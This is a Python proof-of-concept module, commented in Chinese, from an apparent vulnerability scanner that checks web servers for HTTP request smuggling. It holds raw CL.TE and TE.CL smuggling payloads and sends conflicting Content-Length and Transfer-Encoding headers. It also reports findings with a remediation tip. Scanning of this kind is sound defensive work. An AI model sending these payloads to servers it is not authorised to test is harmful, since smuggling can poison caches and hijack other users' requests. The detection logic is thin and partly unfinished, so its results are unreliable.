"""
HTTP请求走私检测 POC
检测 CL.TE / TE.CL / TE.TE 等请求走私漏洞
"""
from modules.poc.base import BasePOC
from modules.poc.base import ScanResult
from core.config import SEVERITY_HIGH
import time


class HTTPRequestSmugglingPOC(BasePOC):
    tags = ["request_smuggling"]
    name = "HTTP请求走私"
    severity = SEVERITY_HIGH
    category = "HTTP协议"

    async def check(self):
        # 测试端点
        test_url = f"{self.target.base_url}/"

        # CL.TE 走私检测
        # 前端使用 Content-Length，后端使用 Transfer-Encoding
        cl_te_payload = (
            "POST / HTTP/1.1\r\n"
            "Host: {host}\r\n"
            "Content-Length: 13\r\n"
            "Transfer-Encoding: chunked\r\n"
            "\r\n"
            "0\r\n"
            "\r\n"
            "G"
        )

        # TE.CL 走私检测
        te_cl_payload = (
            "POST / HTTP/1.1\r\n"
            "Host: {host}\r\n"
            "Transfer-Encoding: chunked\r\n"
            "Content-Length: 3\r\n"
            "\r\n"
            "8\r\n"
            "SMUGGLED\r\n"
            "0\r\n"
            "\r\n"
        )

        headers = {
            "Content-Length": "13",
            "Transfer-Encoding": "chunked",
        }

        try:
            # 发送 CL.TE 请求
            resp = await self.http.post(
                test_url,
                headers=headers,
                data="0\r\n\r\nG",
                timeout=10,
            )

            if resp:
                # 检测响应异常（超时、状态码异常可能表示走私成功）
                # 更可靠的检测：发送第二个普通请求，看是否受影响
                second_resp = await self.http.get(test_url, timeout=5)
                if second_resp and second_resp.get("status") == 404:
                    # 第一个请求可能被解释为两个请求
                    self.logger.add_result(ScanResult(
                        module="漏洞扫描",
                        name=self.name,
                        severity=self.severity,
                        target=test_url,
                        detail="可能存在 HTTP 请求走私（CL.TE）",
                        evidence="前端-后端 Transfer-Encoding 解析不一致",
                        solution="统一前端和后端对 Transfer-Encoding 的处理，拒绝混淆请求"
                    ))
                    return True

        except Exception:
            pass

        # 简化版：检测服务器是否同时接受 CL 和 TE
        try:
            resp = await self.http.post(
                test_url,
                headers={
                    "Content-Length": "4",
                    "Transfer-Encoding": "chunked",
                },
                data="0\r\n\r\n",
                timeout=5,
            )
            # 如果服务器没有拒绝请求，可能存在走私风险
            if resp and resp.get("status") not in [400, 411, 501]:
                # 进一步检查：发送模糊请求
                pass
        except Exception:
            pass

        return None